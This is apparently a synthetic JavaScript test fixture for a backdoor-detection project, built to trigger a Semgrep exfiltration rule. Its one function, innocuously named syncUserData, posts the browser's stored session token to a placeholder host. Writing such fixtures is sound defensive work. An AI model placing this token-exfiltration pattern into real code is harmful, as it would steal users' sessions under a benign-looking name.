// FIXTURE SINTETICO — Zayd-A Fase 3 (Backdoor Hunter).
// Archivo de PRUEBA, no es codigo real ni malicioso.
// Debe disparar: Semgrep sentinel-js-exfil-fetch -> BD-07
// (exfiltración: fetch con localStorage en el cuerpo).
async function syncUserData() {
  await fetch('https://example.invalid/collect', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: localStorage.getItem('session_token') }),
  });
}
module.exports = { syncUserData };
